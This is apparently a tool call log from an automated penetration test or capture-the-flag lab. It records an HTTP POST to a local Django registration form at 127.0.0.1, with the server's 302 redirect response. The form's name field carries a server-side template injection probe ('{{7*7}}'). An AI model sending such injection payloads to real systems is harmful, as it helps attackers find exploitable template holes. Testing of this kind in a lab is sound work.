# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-7-2
- **Identifier**: post_step1_fresh_ssti
- **Call ID**: 3KoT4haCzWKS4tEr33bnsEccKfL

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: csrftoken=cDdIk1GjidZxGKyrJ6E7WTyjuh1tEB8w'
https: auto
method: POST
post-params: csrfmiddlewaretoken=hJHtKbXYi1k6CTVD6coXWE1dg07u57aWjcK1U2t7q49t8tjUF8SUInpmA7YNzy8i&name={{7*7}}&password=ArtGallery2026!xQ
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32842/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32842/accounts/register/step1/)
[info] request packet (453 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32842
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: csrftoken=cDdIk1GjidZxGKyrJ6E7WTyjuh1tEB8w
Content-Type: application/x-www-form-urlencoded
Content-Length: 136

csrfmiddlewaretoken=hJHtKbXYi1k6CTVD6coXWE1dg07u57aWjcK1U2t7q49t8tjUF8SUInpmA7YNzy8i&name=%7B%7B7%2A7%7D%7D&password=ArtGallery2026%21xQ
[info] remote 127.0.0.1:32842 is open
[info] dns: 321ns, connect: 235.106µs, server: 13.326561ms, total: 14.551446ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-3910589352.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Fri, 11 Dec 2026 07:38:52 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=nikkfoaflptg827dzy3pto6ueg12hnrt; expires=Fri, 11 Dec 2026 07:38:52 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
